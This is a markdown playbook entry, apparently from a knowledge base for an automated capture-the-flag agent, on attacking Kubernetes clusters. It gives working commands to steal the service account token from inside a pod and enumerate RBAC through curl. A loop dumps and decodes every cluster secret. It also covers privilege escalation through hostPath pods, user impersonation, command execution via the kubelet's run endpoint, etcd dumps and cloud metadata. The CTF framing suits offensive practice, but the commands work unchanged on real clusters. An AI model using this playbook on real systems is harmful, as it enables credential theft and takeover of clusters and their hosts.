---
id: cloud/kubernetes-attack
title: Kubernetes Cluster Attack & RBAC Abuse
domain: cloud
tags: [kubernetes, k8s, kubectl, serviceaccount, rbac, secrets, kubelet, etcd, pod, dashboard, clusterrole]
triggers: [kubernetes, k8s, kubectl, pod, serviceaccount, token, rbac, clusterrole, secret, apiserver, kubelet, etcd]
summary: Enumerate Kubernetes API/RBAC from a pod or exposed endpoint, read secrets, abuse pod-creation privileges, and reach node/host flags.
---
# Kubernetes Cluster Attack & RBAC Abuse

## 1. Locate API & Credentials
Inside a pod:
```bash
env | rg -i 'KUBE|KUBERNETES|SERVICE|TOKEN'
SA=/var/run/secrets/kubernetes.io/serviceaccount
ls -la $SA; cat $SA/token | cut -d. -f2 | base64 -d 2>/dev/null; echo
APISERVER=https://kubernetes.default.svc
CACERT=$SA/ca.crt
TOKEN=$(cat $SA/token)
```
- Check for `~/.kube/config`, `/etc/kubernetes/*.conf`, mounted kubeconfig, or exposed API on ports 6443/8443/8080.
- If kubeconfig exists: `kubectl --kubeconfig <path> get ns,pods,secrets -A` (if `kubectl` installed; otherwise curl).
- Check node name (`$NODE_NAME`, `hostname`), pod namespace (`cat /var/run/secrets/kubernetes.io/serviceaccount/namespace`).

## 2. Enumerate RBAC & Resources via curl
```bash
AUTH="Authorization: Bearer $TOKEN"
curl -sk --cacert $CACERT -H "$AUTH" $APISERVER/api/v1/namespaces
curl -sk --cacert $CACERT -H "$AUTH" $APISERVER/api/v1/pods
curl -sk --cacert $CACERT -H "$AUTH" $APISERVER/api/v1/secrets
curl -sk --cacert $CACERT -H "$AUTH" $APISERVER/apis
# self subject rules review
curl -sk --cacert $CACERT -H "$AUTH" -H 'Content-Type: application/json' -X POST \
  $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}' | jq
```
- List ClusterRoles/RoleBindings if allowed: `$APISERVER/apis/rbac.authorization.k8s.io/v1/clusterrolebindings`.
- Decode all secrets:
```bash
for s in $(curl -sk --cacert $CACERT -H "$AUTH" $APISERVER/api/v1/secrets | jq -r '.items[].metadata.name'); do
  curl -sk --cacert $CACERT -H "$AUTH" $APISERVER/api/v1/secrets/$s | jq -r '.data | to_entries[] | "\(.key)=\(.value)"' | while IFS='=' read k v; do echo "$s/$k: $(echo "$v" | base64 -d 2>/dev/null)"; done
done
```
- Search secrets for flags/cloud creds/tokens; check `kube-system` for bootstrap tokens.

## 3. Privilege Escalation Paths
- **Create pod/deployment** (`pods/create`): mount hostPath `/` or `hostPID: true`, run `chroot /host cat /flag*`; or mount `kube-system` secrets.
- **Read all secrets** (`secrets/list,get`): find admin kubeconfig, cloud credentials, database passwords, flags.
- **Impersonate** (`impersonate` verb): `curl -H "Impersonate-User: system:admin" ...` or `kubectl --as=system:admin`.
- **Edit privileged workload** (`pods/exec`, `deployments/update`): exec into existing privileged pod or patch deployment to mount host root.
- **Node access via kubelet (10250/10255)**: if anonymous auth or SA token works, list pods and exec/read logs:
```bash
curl -sk https://<node>:10250/pods -H "Authorization: Bearer $TOKEN"
curl -sk https://<node>:10250/run/<ns>/<pod>/<container> -d 'cmd=cat /flag*'
```
- **etcd (2379)**: if accessible with certs, `etcdctl get --prefix /` (etcdctl may be absent; use REST `/v3/kv/range` with base64 keys).
- **Dashboard (8443/3000)**: check exposed dashboard, default SA token, skip-login.
- **Admission/CRD/webhooks**: if able to create MutatingWebhookConfiguration or CRDs, could escalate; rarely needed.
- **Cloud IAM via node**: read node metadata from pod (see `cloud/aws-attack`, `cloud/gcp-attack`) for cluster admin role.

## 4. Flag Hunting
- Secrets (`kube-system`, app namespaces), ConfigMaps, pod env (`kubectl exec -- env`), hostPath `/flag*`, node `/var/lib/kubelet`, `/var/lib/docker/volumes`, etcd values, ServiceAccount tokens with extra permissions.
- Check CronJobs/Jobs that output flags, and initContainers scripts.

## Pitfalls
- Namespace-scoped SA may not list cluster-wide resources; always try `-A`/all namespaces and note 403s.
- `curl` needs `--cacert` or `-k`; API path is `/api/v1` (core) vs `/apis/<group>/<version>`.
- Creating privileged pods may be blocked by PodSecurityAdmission; try existing privileged pods or hostPath in allowed namespaces.
- Log SA identity, namespaces accessible, and flag path in `facts.jsonl`.
